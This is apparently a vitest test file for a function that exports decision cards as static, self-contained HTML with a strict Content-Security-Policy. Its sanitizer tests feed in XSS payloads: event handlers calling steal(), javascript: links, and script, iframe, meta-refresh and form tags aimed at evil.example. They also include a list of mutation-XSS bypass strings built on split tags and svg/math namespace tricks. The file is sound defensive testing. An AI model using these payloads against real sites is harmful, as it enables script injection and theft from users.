import { DomUtils, parseDocument } from "htmlparser2";
import { describe, expect, it } from "vitest";
import { cardBodyMarkup } from "./cardBodyMarkup";
import { buildCardExportHtml, CARD_EXPORT_CSP, type CardExportInput } from "./cardExportHtml";

// A decision card exported with its layout, charts, tables and content as a standalone HTML file
// that opens anywhere and reaches nothing. The question below is a real one a reviewer wrote under
// the marked-table rules (tradeoffChart.test.ts), drawn through the window's own body markup.

const QUESTION = `<fieldset><legend>Which pages should stay signed in for later tasks along with the site?</legend>
<label><input type="radio" name="via" value="as-built" required data-inf-current> Keep every page you open while you hold control</label>
<label><input type="radio" name="via" value="redirects-only" required data-inf-recommended> Keep only pages the site sent you through</label>
<label><input type="radio" name="via" value="site-only" required> Keep no extra pages, only the site itself</label>
<table data-inf-tradeoff>
<tr><th></th><th>Security</th><th>Reliability</th><th>Ship fast</th></tr>
<tr data-inf-option="as-built"><th>Keep every page</th><td data-inf-level="low">later tasks open your mail</td><td data-inf-level="high">every sign-in still works</td><td data-inf-level="high">ready now</td></tr>
<tr data-inf-option="redirects-only"><th>Only pages the site sent you through</th><td data-inf-level="high">pages you opened stay yours</td><td data-inf-level="high">every sign-in still works</td><td data-inf-level="medium">a medium change</td></tr>
<tr data-inf-option="site-only"><th>The site only</th><td data-inf-level="high">nothing extra is kept</td><td data-inf-level="low">sign-in through another service breaks</td><td data-inf-level="high">a small change</td></tr>
</table></fieldset>`;

const PICTURE = "app-frame://images/task-1-0123456789abcdef0123456789abcdef.png";
const PICTURE_BYTES = "data:image/png;base64,iVBORw0KGgo=";

const input = (over: Partial<CardExportInput> = {}): CardExportInput => ({
  language: "en",
  direction: "ltr",
  theme: "dark",
  title: "Which pages stay signed in?",
  kind: { label: "Decision", tone: "accent" },
  taskKey: "INF-12",
  meta: "first mate",
  model: "Fable 5.2",
  bodyHtml: cardBodyMarkup(
    `<p>Pick one. <a href="https://example.com/doc">The doc</a> and <a href="app-frame://x/y">a local one</a>.</p>${QUESTION}<img src="${PICTURE}" alt="the sign-in page">`,
  ).html,
  pictures: { [PICTURE]: PICTURE_BYTES },
  choices: [{ label: "Not now" }, { label: "Approve", default: true }],
  files: [{ name: "plan.pdf", size: "12 KB" }],
  width: 800,
  style: "body{color:red}",
  printStyle: "html[data-theme]{--fg-1:#000}",
  words: {
    exportedFrom: "Exported from Infinitary",
    files: "Files",
    chosen: "chosen",
    pictures: "Pictures",
    version: "Version of Dec 1, 2026, 4:00 PM",
  },
  exportedAt: "Dec 1, 2026, 4:30 PM",
  ...over,
});

const doc = (html: string) => parseDocument(html);
const all = (html: string, name: string) =>
  DomUtils.findAll((node) => node.name === name, doc(html).children);

describe("a card exported as HTML", () => {
  it("carries the title, the head's words, the chart, the picture's bytes and the foot", () => {
    const html = buildCardExportHtml(input());
    expect(DomUtils.textContent(all(html, "title")[0] ?? doc(html))).toBe(
      "Which pages stay signed in?",
    );
    expect(html).toContain("INF-12");
    expect(html).toContain("Fable 5.2");
    // The tradeoff table became its chart: one mark per option.
    expect((html.match(/data-inf-tradeoff-pick="/g) ?? []).length).toBeGreaterThanOrEqual(3);
    expect(html).toContain(`src="${PICTURE_BYTES}"`);
    expect(html).not.toContain("app-frame://");
    expect(html).toContain("plan.pdf · 12 KB");
    expect(
      DomUtils.textContent(
        all(html, "p").find((p) => "data-export-foot" in p.attribs) ?? doc(html),
      ),
    ).toBe("Exported from Infinitary · Dec 1, 2026, 4:30 PM · Version of Dec 1, 2026, 4:00 PM");
  });

  it("is a static file whose policy lets only data addresses load", () => {
    const html = buildCardExportHtml(input());
    expect(CARD_EXPORT_CSP).toBe(
      "default-src 'none'; img-src data:; media-src data:; font-src data:; style-src 'unsafe-inline'; form-action 'none'; base-uri 'none'",
    );
    const meta = all(html, "meta").find(
      (m) => m.attribs["http-equiv"] === "Content-Security-Policy",
    );
    expect(meta?.attribs.content).toBe(CARD_EXPORT_CSP);
    expect(all(html, "script")).toHaveLength(0);
  });

  it("drops what would run or reach out from an author's body, and keeps only the card's own links", () => {
    const attack = `<p onclick="steal()">Hi <a href="javascript:steal()">js</a> <a href="https://example.com/a" target="_top">web</a> <a href="http://example.com/plain">plain http</a> <a href="http://localhost:3000/x">local</a></p>
<meta http-equiv="refresh" content="0;url=https://evil.example/"><base href="https://evil.example/">
<link rel="stylesheet" href="https://evil.example/x.css"><iframe src="https://evil.example/"></iframe>
<object data="https://evil.example/"></object><embed src="https://evil.example/">
<script>fetch("https://evil.example/")</script><img src="https://evil.example/pixel.png" onerror="steal()">
<video src="app-frame://media/rec.mp4" poster="${PICTURE}"></video>
<form action="https://evil.example/"><button formaction="https://evil.example/">go</button></form>`;
    const html = buildCardExportHtml(input({ bodyHtml: attack }));
    const body = all(html, "main")[0];
    const inside = (name: string) => DomUtils.findAll((n) => n.name === name, body?.children ?? []);
    for (const name of ["script", "iframe", "object", "embed", "base", "link", "video"])
      expect(inside(name), name).toHaveLength(0);
    expect(
      DomUtils.findAll(
        (n) => n.name === "meta" && n.attribs["http-equiv"] === "refresh",
        doc(html).children,
      ),
    ).toHaveLength(0);
    expect(html).not.toMatch(/\son[a-z]+\s*=/i);
    expect(html).not.toContain("evil.example");
    expect(inside("a").map((a) => a.attribs.href)).toEqual([
      undefined,
      "https://example.com/a",
      undefined,
      "http://localhost:3000/x",
    ]);
    expect(
      inside("a").every(
        (a) => a.attribs.href === undefined || a.attribs.rel === "noopener noreferrer",
      ),
    ).toBe(true);
  });

  // Tags split so that a pass over the text would put one back once another is removed.
  it.each([
    ['<me onx="1"ta http-equiv="refresh" content="0;url=https://evil.example/">', "meta"],
    ["<me<audio></audio>ta http-equiv=refresh content=0;url=https://evil.example/>", "meta"],
    ["<sc<script>ript>fetch('https://evil.example/')</sc</script>ript>", "script"],
    ["<ifr<noscript></noscript>ame src=https://evil.example/>", "iframe"],
    ["<svg><script>1</script><animate attributeName=href values=javascript:1 /></svg>", "script"],
    [
      '<math><annotation-xml><style><meta http-equiv=refresh content="0;url=https://evil.example/"></style></annotation-xml></math>',
      "meta",
    ],
    [
      '<math><mi><mglyph><style><meta http-equiv=refresh content="0;url=https://evil.example/"></style></mglyph></mi></math>',
      "meta",
    ],
    [
      '<svg><p><style><!--</style><meta http-equiv=refresh content="0;url=https://evil.example/">--></style></p></svg>',
      "meta",
    ],
    [
      '<svg><font color=red><style><!--</style><meta http-equiv=refresh content="0;url=https://evil.example/">--></style></font></svg>',
      "meta",
    ],
    [
      '<svg><div><style><!--</style><meta http-equiv=refresh content="0;url=https://evil.example/">--></style></div></svg>',
      "meta",
    ],
    [
      '<svg><b><style><!--</style><meta http-equiv=refresh content="0;url=https://evil.example/">--></style></b></svg>',
      "meta",
    ],
    [
      '<math><p><style><!--</style><meta http-equiv=refresh content="0;url=https://evil.example/">--></style></p></math>',
      "meta",
    ],
    [
      '<svg><p><title><!--</title><meta http-equiv=refresh content="0;url=https://evil.example/">--></title></p></svg>',
      "meta",
    ],
    [
      '<svg><p><textarea><!--</textarea><meta http-equiv=refresh content="0;url=https://evil.example/">--></textarea></p></svg>',
      "meta",
    ],
    [
      '<math><mtext><malignmark><style><meta http-equiv=refresh content="0;url=https://evil.example/"></style></malignmark></mtext></math>',
      "meta",
    ],
  ])("never lets %s come out as a live %s", (attack, name) => {
    const html = buildCardExportHtml(input({ bodyHtml: attack }));
    const inside = (n: string) =>
      DomUtils.findAll((node) => node.name === n, all(html, "main")[0]?.children ?? []);
    expect(inside(name)).toHaveLength(0);
    expect(inside("animate")).toHaveLength(0);
    // A browser may read a style's text in another parser context than ours, so the
    // text itself must hold no tag.
    expect(html).not.toMatch(/<meta[^>]*refresh/i);
    expect(
      DomUtils.findAll((node) => "http-equiv" in node.attribs, doc(html).children).filter(
        (node) => node.attribs["http-equiv"] !== "Content-Security-Policy",
      ),
    ).toHaveLength(0);
  });

  it("keeps a card's own words that look like a handler or a tag", () => {
    const body =
      "<pre><code>let one = 1;</code></pre><p>Set online = true, and &lt;button onClick={save}&gt; stays.</p>";
    const html = buildCardExportHtml(input({ bodyHtml: body }));
    expect(DomUtils.textContent(all(html, "code")[0] ?? doc(html))).toBe("let one = 1;");
    expect(DomUtils.textContent(all(html, "main")[0] ?? doc(html))).toContain(
      "Set online = true, and <button onClick={save}> stays.",
    );
  });

  it("carries a recording and a sound as data, and gathers a picture group at the foot", () => {
    const body = `<figure data-inf-demo="app-frame://media/demo.mp4"><img src="${PICTURE}" alt="poster"><figcaption>the run</figcaption></figure>
<figure data-inf-sound="app-frame://media/clip.m4a"><figcaption>narration</figcaption></figure>
<figure class="inf-pictures"><img src="${PICTURE}" alt="first"><img src="${PICTURE}" alt="second"></figure>`;
    const html = buildCardExportHtml(
      input({
        bodyHtml: body,
        media: {
          "app-frame://media/demo.mp4": "data:video/mp4;base64,AAAA",
          "app-frame://media/clip.m4a": "data:audio/mp4;base64,BBBB",
        },
      }),
    );
    const video = all(html, "video")[0];
    expect(video?.attribs.src).toBe("data:video/mp4;base64,AAAA");
    expect(video?.attribs.poster).toBe(PICTURE_BYTES);
    expect(all(html, "audio")[0]?.attribs.src).toBe("data:audio/mp4;base64,BBBB");
    expect(html).not.toContain("data-inf-demo");
    const section = all(html, "section").find((n) => "data-export-pictures" in n.attribs);
    expect(DomUtils.textContent(section ?? doc(html))).toContain("Pictures");
    expect(DomUtils.findAll((n) => n.name === "img", section?.children ?? [])).toHaveLength(2);
  });

  it("draws a merge card's risk chart where the window gives it", () => {
    const html = buildCardExportHtml(
      input({ riskHtml: "<section data-export-risk>chart</section>" }),
    );
    expect(all(html, "section").some((n) => "data-export-risk" in n.attribs)).toBe(true);
  });

  it("shows every control inert, a live card's questions unpicked and the options tagged", () => {
    const html = buildCardExportHtml(input());
    const inputs = all(html, "input");
    expect(inputs.length).toBe(3);
    for (const control of inputs) {
      expect(control.attribs.disabled).toBeDefined();
      expect(control.attribs.checked).toBeUndefined();
    }
    const labels = all(html, "label");
    expect(labels.filter((l) => "data-inf-current-label" in l.attribs)).toHaveLength(1);
    // Every option here is required, so the marked one reads Recommended, never Default.
    expect(labels.filter((l) => "data-inf-recommended-label" in l.attribs)).toHaveLength(1);
    expect(labels.filter((l) => "data-inf-default-label" in l.attribs)).toHaveLength(0);
    expect(all(html, "button").every((b) => b.attribs.disabled !== undefined)).toBe(true);
  });

  it("shows a past card's submitted answer picked and its chosen button marked", () => {
    const html = buildCardExportHtml(
      input({
        answers: [{ name: "via", values: ["site-only"] }],
        choices: [{ label: "Not now" }, { label: "Approve", default: true, chosen: true }],
      }),
    );
    const checked = all(html, "input").filter((i) => i.attribs.checked !== undefined);
    expect(checked.map((i) => i.attribs.value)).toEqual(["site-only"]);
    const chosen = all(html, "button").filter((b) => "data-chosen" in b.attribs);
    expect(chosen.map((b) => DomUtils.textContent(b))).toEqual(["Approve ✓"]);
  });

  it("speaks the app's language and direction and keeps a title from ending a style element", () => {
    const html = buildCardExportHtml(
      input({
        language: "ar",
        direction: "rtl",
        title: "<b>x</b>",
        style: "a{}</style><script>1</script>",
      }),
    );
    expect(html).toContain('<html lang="ar" dir="rtl"');
    expect(html).toContain("&lt;b&gt;x&lt;/b&gt;");
    expect(all(html, "script")).toHaveLength(0);
  });

  it("words an optional question's marked option Default, and tags a select's options", () => {
    const body = `${QUESTION.replaceAll(" required", "")}
<select name="s" required><option value="x" data-inf-current>X</option><option value="y" data-inf-recommended>Y</option></select>`;
    const html = buildCardExportHtml(
      input({
        bodyHtml: cardBodyMarkup(body).html,
        answers: [{ name: "via", values: ["redirects-only"] }],
      }),
    );
    const labels = all(html, "label");
    expect(labels.filter((l) => "data-inf-default-label" in l.attribs)).toHaveLength(1);
    expect(labels.filter((l) => "data-inf-recommended-label" in l.attribs)).toHaveLength(0);
    const picked = DomUtils.findAll(
      (n) => "data-inf-tradeoff-picked" in n.attribs,
      doc(html).children,
    );
    expect(picked.map((n) => n.attribs["data-inf-tradeoff-pick"])).toEqual(["redirects-only"]);
    const lines = DomUtils.findAll(
      (n) => "data-inf-as-built" in n.attribs || "data-inf-recommendation" in n.attribs,
      doc(html).children,
    ).map((n) => DomUtils.textContent(n));
    expect(lines).toEqual(["As built: X", "Recommended: Y"]);
  });

  it("fills a past card's typed answer and its Something else words", () => {
    const body = `<p><label>Name <input type="text" name="n"></label></p><p><textarea name="t"></textarea></p>
<fieldset><label><input type="radio" name="w" value="a"> A</label><label><input type="radio" name="w" value="__else" data-inf-write-in> Something else</label></fieldset>`;
    const html = buildCardExportHtml(
      input({
        bodyHtml: body,
        answers: [
          { name: "n", values: ["Ana"] },
          { name: "t", values: ["two\nlines"] },
          { name: "w", values: [], written: "my own words" },
        ],
      }),
    );
    expect(all(html, "input").find((i) => i.attribs.name === "n")?.attribs.value).toBe("Ana");
    expect(DomUtils.textContent(all(html, "textarea")[0] ?? doc(html))).toBe("two\nlines");
    expect(
      all(html, "input").find((i) => i.attribs.value === "__else")?.attribs.checked,
    ).toBeDefined();
    const written = all(html, "div").find((n) => "data-export-written" in n.attribs);
    expect(DomUtils.textContent(written ?? doc(html))).toBe("my own words");
  });
});
